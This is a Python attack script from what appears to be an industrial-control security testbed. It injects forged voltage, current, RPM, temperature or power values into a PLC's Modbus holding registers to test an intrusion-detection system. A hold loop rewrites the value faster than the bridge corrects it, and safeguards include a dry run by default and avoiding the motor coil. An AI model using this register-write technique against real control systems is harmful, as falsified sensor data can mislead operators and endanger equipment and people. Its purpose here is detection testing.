"""False-data injection -- corrupts one of the FDIA-mirror holding registers
directly over Modbus, the way a network attacker would (malicious write, or
what an ARP-MITM would achieve). See ids/bridge.py + plc-config/README.md's
"FDIA target" for what these registers are and why they exist at all.

Exercises Stage 6c (electrical self-consistency -- a naive edit of one
register breaks the apparent-power identity) and 6e (independent-vs-reported
-- the corrupted value no longer matches the IDS's own ground-truth serial
reading). Safe: writes only to the mirror registers, never coil 0 -- doesn't
touch the SSR/motor. ids/bridge.py is still running and will overwrite the
injected value on its next cycle (~0.5s later) unless --hold keeps
rewriting it, which is closer to a real sustained attack.

    python attack/fdia_inject.py --register voltage --value 250.0 --yes
    python attack/fdia_inject.py --register voltage --value 250.0 --hold 5 --yes
"""
from __future__ import annotations

import argparse
import sys
import time

from lib import describe_failure, is_gateway_block, labelled_run, load_config, plc_client

# (config key, fixed-point scale) -- must match plc-config/scada_target.st's comments
_REGISTERS = {
    "voltage": ("hr_voltage", 10),
    "current": ("hr_current", 100),
    "rpm": ("hr_rpm", 1),
    "temp": ("hr_temp", 10),
    "power": ("hr_power", 10),
}


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--register", choices=sorted(_REGISTERS), required=True)
    p.add_argument("--value", type=float, required=True, help="the fake physical-unit value to inject")
    p.add_argument("--hold", type=float, default=0.0,
                    help="keep rewriting the fake value for this many seconds "
                         "(0 = a single write, then ids/bridge.py overwrites it on its next cycle)")
    p.add_argument("--yes", action="store_true",
                    help="actually run against the real PLC -- without this, dry-run only")
    return p.parse_args()


def inject(cfg: dict, register: str, value: float, hold: float) -> None:
    plc = cfg["plc"]
    key, scale = _REGISTERS[register]
    addr = plc[key]
    reg_value = max(-32768, min(32767, round(value * scale)))

    client, _ = plc_client(cfg)
    try:
        t0 = time.monotonic()
        writes = 0
        blocked = other_errors = 0
        while True:
            result = client.write_register(addr, reg_value, device_id=plc["unit_id"])
            writes += 1
            if result.isError():
                if is_gateway_block(result):
                    blocked += 1
                else:
                    other_errors += 1
                    print(f"fdia-inject: {describe_failure(result)} at register {addr}")
            if hold <= 0 or time.monotonic() - t0 >= hold:
                break
            time.sleep(0.1)  # faster than bridge's 2Hz cycle, so the fake value keeps winning
    finally:
        client.close()
    landed = writes - blocked - other_errors
    print(f"fdia-inject: {register}={value} (register {addr} = {reg_value}): {writes} attempts, "
          f"{landed} reached the PLC, {blocked} BLOCKED BY SECURITY GATEWAY, {other_errors} other errors")


def main() -> int:
    args = parse_args()
    cfg = load_config()
    plc = cfg["plc"]

    if not args.yes:
        print(f"DRY RUN -- would inject {args.register}={args.value} into the mirror register "
              f"against {plc['ip']}:{plc['port']}" + (f", held for {args.hold}s" if args.hold else ""))
        print("Pass --yes to actually run this against the hardware. Never touches coil 0 / the SSR/motor.")
        return 0

    with labelled_run("fdia_inject", params=vars(args)):
        inject(cfg, args.register, args.value, args.hold)
    return 0


if __name__ == "__main__":
    sys.exit(main())
